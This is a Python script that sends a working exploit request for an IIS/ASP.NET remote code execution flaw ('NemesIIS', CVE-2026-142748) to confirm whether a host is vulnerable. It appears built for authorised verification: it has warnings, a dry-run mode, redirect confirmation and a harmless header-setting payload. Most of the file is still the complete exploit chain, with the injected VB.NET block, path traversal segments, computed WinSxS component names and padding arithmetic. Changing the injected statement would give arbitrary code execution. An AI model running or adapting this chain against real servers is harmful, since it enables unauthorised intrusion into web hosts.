#!/usr/bin/env python3
"""
nemesiis_verify.py -- active verification for CVE-2026-142748 (NemesIIS).

    *** THIS SCRIPT SENDS THE ACTUAL EXPLOIT REQUEST. ***
    Run only against systems you own and are authorised to test.

Defensive use: confirm that a host is exploitable before remediation, and
that it no longer is afterwards. The injected code only sets a response
header (X-Marker) to a token generated for this run.

Usage:

  python3 nemesiis_verify.py <target>
  python3 nemesiis_verify.py https://10.0.0.5:8443 --marker my-unique-id
  python3 nemesiis_verify.py 10.0.0.5 --dry-run
  python3 nemesiis_verify.py 10.0.0.5 --winsxs-component <name> [--winsxs-component <name> ...]

What it sends:

  1. GET /                       baseline (is the server answering?)
  2. one verification GET per WinSxS component name, until the marker
     comes back. Without --winsxs-component the built-in list is used.
  3. GET /                       health check; a changed answer is reported

  If GET / redirects within the same host (http -> https, / -> /login) the
  redirect is followed and the test runs against where it ended up. For a
  redirect to another host the script asks first ("Send the exploit test
  to <host> instead?"); without a terminal the answer is no, and
  --follow-other-host answers yes. --no-follow turns following off.

Verdicts and exit codes:

  VULNERABLE     1   The response carries X-Marker with this run's token:
                     code sent in the URL ran on the server.

  NOT_CONFIRMED  0   The server answered, no marker. NOT proof of a patch.
                     404: the component name is not on the host, or IIS
                          Request Filtering denied the URL.
                     400: patched, legacy path handling off (httpRuntime
                          targetFramework >= 4.6.2), or the cookieless
                          ISAPI filter is removed.

  INCONCLUSIVE   3   Every request was redirected or refused before it
                     reached ASP.NET (3xx, 401/403, 429, 502-504). Test the
                     URL the application really answers on.

  ERROR          2   No HTTP answer, or bad arguments.

Limitations:

  * The WinSxS component directory name differs between Windows builds. The
    built-in list has the public writeup's name and the two Windows Server
    2022 (build 20348) names. For other builds take the name from
    Get-NemesIISHostState.ps1 ("WinSxS webadmin comps") and pass it here.
  * Tests the site root only, not an application in a sub-path.
  * Not yet run against a patched host; the host check (System.Web.dll
    version) stays the authoritative answer on patch state.
  * Each successful run compiles one page on the target: a file under
    "Temporary ASP.NET Files", loaded until the app pool recycles, and a
    LIKELY line in the IIS log (user agent nemesiis-verify/1.0).

Reference: https://www.slcyber.io/research/nemesiis-writeup
"""

from __future__ import annotations

import argparse
import http.client
import ipaddress
import re
import ssl
import sys
import uuid
from urllib.parse import urljoin, urlsplit

UA = "nemesiis-verify/1.0 (authorised exploit verification)"

# A marker that goes into the request unescaped. Anything outside this set
# (a slash, a quote, whitespace, non-ASCII, or an over-long value) corrupts
# the request path and makes every verdict meaningless, so reject it early.
MARKER_RE = re.compile(r"\A[A-Za-z0-9._-]{1,64}\Z")

# The page the chain compiles: default.aspx of the "aspnet_webadmin" WinSxS
# component. The directory name is
#   <arch>_netfx4-aspnet_webadmin_<token>_<version>_none_<hash>
# and the hash is derived from the other parts (winsxs_name below), so a
# component version number is all that is needed to build the name. The
# version differs between Windows builds. Every candidate is tried in turn;
# one that does not exist on the target just answers 404.
WINSXS_COMPONENT = "netfx4-aspnet_webadmin"
WINSXS_TOKEN = "b03f5f7f11d50a3a"
WINSXS_ARCHS = ("x86", "amd64")
VERSION_RE = re.compile(r"\A\d{1,5}(\.\d{1,5}){3}\Z")

# (version, where it is found, evidence). "lab" = this script returned
# VULNERABLE against that system; "public" = listed in public checkers for this
# CVE (nuclei-templates, PoC repositories) and not run here. Every public
# directory name that was available with its hash matched winsxs_name().
NETFX4_VERSIONS = (
    ("4.0.15920.100", "writeup example; .NET 4.8.1 on Windows 11 24H2+", "public"),
    ("4.0.15806.0", "Windows Server 2022, Windows 11 21H2", "lab 2026-12-09"),
    ("4.0.15912.0", "Windows Server 2025, Windows 11 22H2-24H2", "public"),
    ("4.0.15713.0", "Windows Server 2019, Windows 10 1809", "public"),
    ("4.0.14305.0", "Windows Server 2016, Windows 10 1607", "public"),
    ("4.0.15805.0", "Windows 10 1903-22H2", "public"),
    ("4.0.15671.0", "Windows 10 1803", "public"),
    ("4.0.15840.3", ".NET 4.8.1 offline installer", "public"),
    ("4.0.15744.161", ".NET 4.8 offline installer", "public"),
    ("4.0.15552.17062", ".NET 4.7.2 offline installer", "public"),
    ("4.0.14928.17072", ".NET 4.7.1 offline installer", "public"),
    ("4.0.14320.17035", ".NET 4.7 offline installer", "public"),
    ("4.0.10608.17020", ".NET 4.6.2 offline installer", "public"),
    # Windows 8 / 8.1 / Server 2012 / 2012 R2 (no fix listed for 2012 / R2)
    ("4.0.9696.16561", "Windows 8.x / Server 2012 family", "public"),
    ("4.0.9680.16462", "Windows 8.x / Server 2012 family", "public"),
    ("4.0.9664.16426", "Windows 8.x / Server 2012 family", "public"),
    ("4.0.9648.17035", "Windows 8.x / Server 2012 family", "public"),
    ("4.0.9632.17020", "Windows 8.x / Server 2012 family", "public"),
    ("4.0.9296.16561", "Windows 8.x / Server 2012 family", "public"),
    ("4.0.9280.16462", "Windows 8.x / Server 2012 family", "public"),
    ("4.0.9264.16426", "Windows 8.x / Server 2012 family", "public"),
    ("4.0.9248.17035", "Windows 8.x / Server 2012 family", "public"),
    ("4.0.9232.17020", "Windows 8.x / Server 2012 family", "public"),
)
# The .NET 2.0/3.5 copy of the same tool ("netfx-", versioned like the OS). It
# is only another file to compile; present where the 3.5 payload is on disk.
NETFX2_COMPONENT = "netfx-aspnet_webadmin"
NETFX2_VERSIONS = (
    ("10.0.19041.1", "Windows 10 2004-22H2", "public"),
    ("10.0.17134.1", "Windows 10 1803", "public"),
    ("10.0.14393.0", "Windows Server 2016, Windows 10 1607", "public"),
    ("6.3.9600.16384", "Windows 8.1 / Server 2012 R2", "public"),
)
KNOWN_VERSIONS = tuple(v for v, _, _ in NETFX4_VERSIONS + NETFX2_VERSIONS)


def _sxs_hash_str(text: str) -> int:
    parts = [0, 0, 0, 0]
    for i, ch in enumerate(text.lower()):
        parts[i % 4] = (parts[i % 4] * 0x1003F + ord(ch)) & 0xFFFFFFFF
    return (parts[0] * 0x1E5FFFFFD27 + parts[1] * 0xFFFFFFDC00000051
            + parts[2] * 0x1FFFFFFF7 + parts[3]) & 0xFFFFFFFFFFFFFFFF


def winsxs_name(arch: str, version: str, component: str = "") -> str:
    """WinSxS directory name of the webadmin component for one version.

    Without `component` the family follows from the version: 4.x is the
    .NET 4 component, anything else the .NET 2.0/3.5 one.
    """
    if not component:
        component = (WINSXS_COMPONENT if version.startswith("4.")
                     else NETFX2_COMPONENT)
    total = 0
    for key, value in (("name", component), ("version", version),
                       ("publickeytoken", WINSXS_TOKEN),
                       ("processorarchitecture", arch)):
        pair = (_sxs_hash_str(key) * 0x1FFFFFFF7 + _sxs_hash_str(value))
        total = (total * 0x1FFFFFFF7 + pair) & 0xFFFFFFFFFFFFFFFF
    return (f"{arch}_{component}_{WINSXS_TOKEN}_{version}_none_"
            f"{total:016x}")


def winsxs_candidates(versions) -> list:
    """x86 names for every version first, then the amd64 ones."""
    return [winsxs_name(arch, ver) for arch in WINSXS_ARCHS for ver in versions]


DEFAULT_WINSXS = winsxs_name("x86", KNOWN_VERSIONS[0])
KNOWN_WINSXS = tuple(winsxs_candidates(KNOWN_VERSIONS))
WINSXS_RE = re.compile(r"\A[A-Za-z0-9._-]{1,200}\Z")

EXIT_NOT_CONFIRMED, EXIT_VULNERABLE, EXIT_ERROR, EXIT_INCONCLUSIVE = 0, 1, 2, 3

COLOUR_RED = "\033[1;31m"
COLOUR_GREEN = "\033[0;32m"
COLOUR_YELLOW = "\033[1;33m"
COLOUR_CYAN = "\033[0;36m"
RESET = "\033[0m"


def _c(colour: str, text: str) -> str:
    return f"{colour}{text}{RESET}" if sys.stdout.isatty() else text


def is_ip_literal(host: str) -> bool:
    try:
        ipaddress.ip_address(host.strip("[]"))
        return True
    except ValueError:
        return False


def parse_target(raw: str):
    """Parse target into (scheme|None, host, port|None)."""
    raw = raw.strip()
    if not raw:
        raise ValueError("empty target")
    if "://" in raw:
        parts = urlsplit(raw)
        if parts.scheme not in ("http", "https"):
            raise ValueError(f"unsupported scheme: {parts.scheme}")
        if not parts.hostname:
            raise ValueError("no host in URL")
        host = f"[{parts.hostname}]" if ":" in parts.hostname else parts.hostname
        return parts.scheme, host, parts.port
    if raw.startswith("["):
        close = raw.find("]")
        if close == -1:
            raise ValueError("unterminated IPv6 literal")
        host = raw[: close + 1]
        rest = raw[close + 1:]
        port = int(rest[1:]) if rest.startswith(":") else None
        return None, host, port
    if raw.count(":") == 1:
        host, _, port_s = raw.partition(":")
        return None, host, int(port_s)
    if raw.count(":") > 1:
        return None, f"[{raw}]", None
    return None, raw, None


def host_header(scheme: str, host: str, port: int) -> str:
    default = 443 if scheme == "https" else 80
    return host if port == default else f"{host}:{port}"


# ---------------------------------------------------------------------------
# Payload construction
# ---------------------------------------------------------------------------

# Unicode code points used in the exploit:
#   U+2028  LINE SEPARATOR  -- statement separator in the injected VB.NET
#   U+201C  LEFT DOUBLE QUOTATION MARK   -- string delimiter (Gadget C)
#   U+201D  RIGHT DOUBLE QUOTATION MARK  -- string delimiter (Gadget C)
#
# These are percent-encoded as UTF-8 in the URL.

SEP = "%E2%80%A8"       # U+2028
LQ  = "%E2%80%9C"       # U+201C  "
RQ  = "%E2%80%9D"       # U+201D  "


# Number of "/.../" segments (Gadget A). Each one is ".." to the legacy path
# normaliser; surplus ones are clamped at the drive root, so 8 covers a web
# root up to seven directories deep (C:\inetpub\wwwroot is two).
TRAVERSAL_DEPTH = 8


def vb_block(marker: str, header: str = "X-Marker") -> str:
    """The injected VB.NET, percent-encoded exactly as in the writeup.

    It becomes one path segment, so it must not contain "/" (the marker and
    header name are validated for that before this is called).
    """
    lines = [
        f":{RQ},1)",                    # ':' forces the long-path branch; ”,1) closes #ExternalSource("
        "%23If%20P=0",
        "End%20Sub",
        "Shared%20Sub%20New",           # type initialiser: runs before the request fails
        "Dim%20r=HttpContext.Current.Response",
        f"r.Headers({LQ}{header}{RQ})={LQ}{marker}{RQ}",
        "r.End",
        "End%20Sub",
        "Sub%20R(__ctrl)",              # swallows the rest of the original Sub
        "%23Const%20P=1",               # later copies of the file name are skipped
        "%23EndIf",
        "'",                            # comments out the rest of the file name
    ]
    return SEP.join(lines)


def build_payload_path(marker: str, winsxs: str, header: str = "X-Marker",
                       depth: int = TRAVERSAL_DEPTH) -> str:
    r"""Construct the exploit request target (path and query).

    Layout, from the public writeup:

      /(X(A))/<vb>/.../ x depth /Windows/WinSxS/<component>/default.aspx/<pad>/..?<\.. x n>?x

    Two lengths have to agree or the request does something else entirely:

    * n, the number of "\.." groups, must equal the number of path segments
      in front of them (the VB segment, the "..." segments, the four target
      segments and the "?" that ends up in the path). ASP.NET then reduces
      Request.Path to "/", which is what lets the ':' and the long URL past
      its checks. Too few and the answer is a plain 400.

    * <pad> must be exactly 3*n characters. The cookieless rewrite keeps a
      stale query pointer len(pad)+1 characters after the "?"; that has to
      land on the second "?", i.e. right behind the 1+3*n characters of
      "?\..\.. ...". A longer pad points past the end of the buffer: IIS then
      reads unrelated process memory and the worker process can crash.
    """
    segments = ([vb_block(marker, header)] + ["..."] * depth
                + ["Windows", "WinSxS", winsxs, "default.aspx"])
    n = len(segments) + 1               # +1: the "?" pseudo-segment
    pad = "s" * (3 * n)
    return ("/(X(A))/" + "/".join(segments) + "/" + pad
            + "/..?" + "\\.." * n + "?x")


# ---------------------------------------------------------------------------
# HTTP request
# ---------------------------------------------------------------------------

def http_get(scheme: str, host: str, port: int, path: str,
             timeout: float, verify_tls: bool) -> dict:
    """Send one GET and return status + headers (lower-cased names)."""
    bare = host.strip("[]")
    if scheme == "https":
        ctx = ssl.create_default_context()
        if not verify_tls:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        conn = http.client.HTTPSConnection(bare, port, context=ctx,
                                           timeout=timeout)
    else:
        conn = http.client.HTTPConnection(bare, port, timeout=timeout)

    try:
        conn.putrequest("GET", path, skip_host=True, skip_accept_encoding=True)
        conn.putheader("Host", host_header(scheme, host, port))
        conn.putheader("User-Agent", UA)
        conn.putheader("Accept", "*/*")
        conn.putheader("Accept-Encoding", "identity")
        conn.putheader("Connection", "close")
        conn.endheaders()

        resp = conn.getresponse()
        resp.read(8192)
        return {
            "status": resp.status,
            "headers": {k.lower(): v for k, v in resp.getheaders()},
        }
    finally:
        try:
            conn.close()
        except Exception:
            pass


REDIRECT_STATUSES = frozenset({301, 302, 303, 307, 308})
MAX_REDIRECTS = 5


def redirect_target(scheme: str, host: str, port: int, path: str,
                    location: str):
    """Resolve a Location header against the current URL.

    Returns (scheme, host, port, path, same_host), or None when the Location
    is not an http(s) URL. same_host is False when the redirect leaves the
    host name the operator gave; the caller must ask before going there.
    """
    base = f"{scheme}://{host_header(scheme, host, port)}{path}"
    parts = urlsplit(urljoin(base, location))
    if parts.scheme not in ("http", "https") or not parts.hostname:
        return None
    same = parts.hostname.lower() == host.strip("[]").lower()
    new_host = host if same else (
        f"[{parts.hostname}]" if ":" in parts.hostname else parts.hostname)
    new_port = parts.port or (443 if parts.scheme == "https" else 80)
    new_path = parts.path or "/"
    if parts.query:
        new_path += "?" + parts.query
    return parts.scheme, new_host, new_port, new_path, same


def confirm(question: str) -> bool:
    """Ask on the terminal; anything but y/yes, or no terminal, means no."""
    if not sys.stdin.isatty():
        return False
    try:
        return input(question).strip().lower() in ("y", "yes")
    except (EOFError, KeyboardInterrupt):
        print()
        return False


# Answers that mean something in front of ASP.NET took the request: a redirect
# (http -> https, login), an auth or WAF block, rate limiting, a dead backend.
BLOCKED_STATUSES = frozenset({301, 302, 303, 307, 308, 401, 403, 405, 406,
                              407, 429, 502, 503, 504})

STATUS_HINTS = {
    400: "rejected before the page was compiled: the host is patched, the "
         "application targets .NET 4.6.2 or later (legacy path handling off), "
         "or the cookieless filter is not active",
    404: "page not found: this WinSxS component is not on the host, or IIS "
         "Request Filtering denied the URL (404.5)",
    500: "the request reached ASP.NET but the injected code did not run",
}


def classify(attempts) -> str:
    """Overall verdict from the per-component attempts.

    Each attempt is a dict with "status" (int or None), "marker" (the header
    value or "") and "error" (str or None).
    """
    if any(a["marker"] for a in attempts):
        return "VULNERABLE"
    answered = [a for a in attempts if a["status"] is not None]
    if not answered:
        return "ERROR"
    if all(a["status"] in BLOCKED_STATUSES for a in answered):
        return "INCONCLUSIVE"
    return "NOT_CONFIRMED"


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main(argv=None) -> int:
    ap = argparse.ArgumentParser(
        description=(
            "NemesIIS / CVE-2026-142748 active exploit verification.\n"
            "Sends the actual RCE payload and checks for proof of code execution.\n"
            "Run ONLY against systems you own and are authorised to test."
        ),
        epilog=(
            "exit codes: 0 NOT_CONFIRMED, 1 VULNERABLE, 2 ERROR, "
            "3 INCONCLUSIVE (blocked or redirected before ASP.NET)"
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    ap.add_argument("target", help="URL or host[:port] to test")
    ap.add_argument("--marker", default=None,
                    help="marker value, [A-Za-z0-9._-]{1,64} "
                         "(default: random UUID4)")
    ap.add_argument("--winsxs-component", action="append", metavar="NAME",
                    help="WinSxS component directory to try; repeatable. "
                         "Default: every name in the built-in list. Take the "
                         "host's own from Get-NemesIISHostState.ps1.")
    ap.add_argument("--winsxs-version", action="append", metavar="VER",
                    help="component version to try in addition to the "
                         "built-in ones, e.g. 4.0.15806.0; repeatable. The "
                         "x86 and amd64 directory names are derived from it.")
    ap.add_argument("--timeout", type=float, default=30.0,
                    help="seconds per request (default 30; the first hit "
                         "compiles a page, which takes a few seconds)")
    ap.add_argument("--verify-tls", action="store_true",
                    help="verify TLS certificates (default: skip verification)")
    ap.add_argument("--no-follow", action="store_true",
                    help="do not follow a same-host redirect of GET / "
                         "(http -> https, / -> /login) before testing")
    ap.add_argument("--follow-other-host", action="store_true",
                    help="follow a redirect of GET / to another host name "
                         "without asking (default: ask on the terminal; "
                         "without a terminal it is not followed)")
    ap.add_argument("--dry-run", action="store_true",
                    help="print the requests without sending anything")
    args = ap.parse_args(argv)

    marker = args.marker or str(uuid.uuid4())
    if not MARKER_RE.match(marker):
        print("bad --marker: use 1-64 characters from A-Z a-z 0-9 . _ -",
              file=sys.stderr)
        return EXIT_ERROR

    for ver in args.winsxs_version or ():
        if not VERSION_RE.match(ver):
            print(f"bad --winsxs-version: {ver!r} (expected a.b.c.d)",
                  file=sys.stderr)
            return EXIT_ERROR
    if args.winsxs_component:
        components = (list(args.winsxs_component)
                      + winsxs_candidates(args.winsxs_version or ()))
    else:
        versions = list(args.winsxs_version or ()) + list(KNOWN_VERSIONS)
        components = winsxs_candidates(dict.fromkeys(versions))
    components = list(dict.fromkeys(components))
    for comp in components:
        if not WINSXS_RE.match(comp):
            print(f"bad --winsxs-component: {comp!r} (a directory name, "
                  "no slashes)", file=sys.stderr)
            return EXIT_ERROR

    try:
        scheme, host, port = parse_target(args.target)
    except ValueError as exc:
        print(f"bad target: {exc}", file=sys.stderr)
        return EXIT_ERROR

    # Resolve scheme and port.
    if scheme and port:
        pass
    elif scheme:
        port = 443 if scheme == "https" else 80
    elif port:
        scheme = "https" if port in (443, 8443) else "http"
    else:
        scheme, port = "https", 443

    print("NemesIIS exploit verification -- CVE-2026-142748")
    print(_c(COLOUR_YELLOW,
             "*** THIS SENDS THE ACTUAL EXPLOIT. Use only on systems you own. ***"))
    print(f"Target : {scheme}://{host}:{port}")
    print(f"Marker : {marker}")
    print(f"WinSxS : {len(components)} component name(s) to try")

    if args.dry_run:
        for comp in components:
            path = build_payload_path(marker, comp)
            print(f"\n{_c(COLOUR_CYAN, '-- dry run: request that would be sent --')}")
            print(f"GET {path} HTTP/1.1")
            print(f"Host: {host_header(scheme, host, port)}")
            print(f"User-Agent: {UA}")
            print("Accept: */*")
            print("Accept-Encoding: identity")
            print("Connection: close")
        print(f"\n(nothing sent; {len(components)} request(s), marker={marker})")
        return EXIT_NOT_CONFIRMED

    def get(path):
        return http_get(scheme, host, port, path, args.timeout, args.verify_tls)

    # Baseline: is anything answering at all, and what does "healthy" look
    # like? A redirect that stays on this host (http -> https, / -> /login)
    # is followed, and the test then runs against where it ended up.
    health_path = "/"
    try:
        for _hop in range(MAX_REDIRECTS + 1):
            before = get(health_path)
            location = before["headers"].get("location", "")
            if (before["status"] not in REDIRECT_STATUSES or not location
                    or args.no_follow):
                break
            target = redirect_target(scheme, host, port, health_path, location)
            if target is None:
                break
            new_url = f"{target[0]}://{target[1]}:{target[2]}{target[3]}"
            if target[:4] == (scheme, host, port, health_path):
                break
            if not target[4]:
                print(f"GET {health_path} : HTTP {before['status']} -> "
                      f"ANOTHER HOST: {new_url}")
                if not (args.follow_other_host or confirm(
                        f"Send the exploit test to {target[1]} instead? "
                        f"Only if that host is yours. [y/N] ")):
                    print("Not followed. To test that host, answer y, pass "
                          "--follow-other-host, or run this script against it.")
                    break
                print(f"Following to {target[1]} (confirmed by the operator).")
            else:
                print(f"GET {health_path} : HTTP {before['status']} -> "
                      f"{new_url} (followed)")
            scheme, host, port, health_path = target[:4]
    except Exception as exc:
        print(_c(COLOUR_YELLOW,
                 f"\nERROR -- GET {health_path} failed: "
                 f"{type(exc).__name__}: {exc}"))
        return EXIT_ERROR
    server = before["headers"].get("server", "-")
    print(f"GET {health_path} : HTTP {before['status']}  (Server: {server})")
    if health_path != "/":
        print(f"Testing the site root of {scheme}://{host}:{port}")
    print()

    attempts = []
    for comp in components:
        attempt = {"component": comp, "status": None, "marker": "",
                   "error": None}
        try:
            res = get(build_payload_path(marker, comp))
            attempt["status"] = res["status"]
            attempt["marker"] = res["headers"].get("x-marker", "")
            shown = f"HTTP {res['status']}"
            if attempt["marker"]:
                shown += f"  X-Marker: {attempt['marker']}"
            if res["status"] in REDIRECT_STATUSES and res["headers"].get("location"):
                shown += f"  Location: {res['headers']['location'][:120]}"
        except Exception as exc:
            attempt["error"] = f"{type(exc).__name__}: {exc}"
            shown = attempt["error"]
        attempts.append(attempt)
        print(f"  {comp}\n    -> {shown}")
        if attempt["marker"]:
            break
        if (len(attempts) == 1 and before["status"] in REDIRECT_STATUSES
                and attempt["status"] in REDIRECT_STATUSES):
            print("  GET / and the first test request were both redirected; "
                  "not sending the remaining ones.")
            break

    # The chain itself does not disturb the worker process. Check anyway: a
    # dead site after the test is something the operator has to know about.
    try:
        after = get(health_path)
        if after["status"] != before["status"]:
            print(_c(COLOUR_YELLOW,
                     f"\nWARNING: GET {health_path} answered HTTP "
                     f"{before['status']} before the test and HTTP "
                     f"{after['status']} after it."))
    except Exception as exc:
        print(_c(COLOUR_YELLOW,
                 f"\nWARNING: GET {health_path} worked before the test and fails now "
                 f"({type(exc).__name__}: {exc}). Check the application pool."))

    verdict = classify(attempts)
    hit = next((a for a in attempts if a["marker"]), None)

    if verdict == "VULNERABLE" and hit["marker"] == marker:
        print(f"\n{_c(COLOUR_RED, 'VULNERABLE')} -- the response carries "
              f"X-Marker with this run's value: code sent in the URL ran on "
              f"the server.")
        print(f"  Marker    : {marker}")
        print(f"  Component : {hit['component']}")
        print("Patch (December 2026 .NET Framework update) and restart the host.")
        return EXIT_VULNERABLE
    if verdict == "VULNERABLE":
        print(f"\n{_c(COLOUR_RED, 'VULNERABLE')} -- an X-Marker header came "
              f"back, with a value this run did not send.")
        print(f"  Marker sent : {marker}")
        print(f"  Marker recv : {hit['marker']}")
        print("Something on the path sets that header; treat the host as "
              "vulnerable until the host check says otherwise.")
        return EXIT_VULNERABLE
    if verdict == "ERROR":
        print(f"\n{_c(COLOUR_YELLOW, 'ERROR')} -- no exploit request got an "
              f"HTTP answer (GET / did). A device in front of the server may "
              f"be dropping them.")
        return EXIT_ERROR
    if verdict == "INCONCLUSIVE":
        seen = sorted({a["status"] for a in attempts if a["status"]})
        print(f"\n{_c(COLOUR_YELLOW, 'INCONCLUSIVE')} -- every request was "
              f"redirected or refused (HTTP {', '.join(map(str, seen))}) "
              f"before it reached ASP.NET.")
        print("Test the URL the application really answers on (https, the "
              "right host name), or from behind the WAF.")
        return EXIT_INCONCLUSIVE

    print(f"\n{_c(COLOUR_GREEN, 'NOT_CONFIRMED')} -- no X-Marker header came back.")
    print("This does NOT prove the host is patched.")
    for status in sorted({a["status"] for a in attempts if a["status"]}):
        hint = STATUS_HINTS.get(status)
        if hint:
            print(f"  HTTP {status}: {hint}")
    print("If every answer is 404, get the host's own component name from "
          "Get-NemesIISHostState.ps1\n(WinSxS webadmin comps) and pass it "
          "with --winsxs-component. The patch state itself is\nthe "
          "System.Web.dll version that script reports.")
    return EXIT_NOT_CONFIRMED


if __name__ == "__main__":
    sys.exit(main())
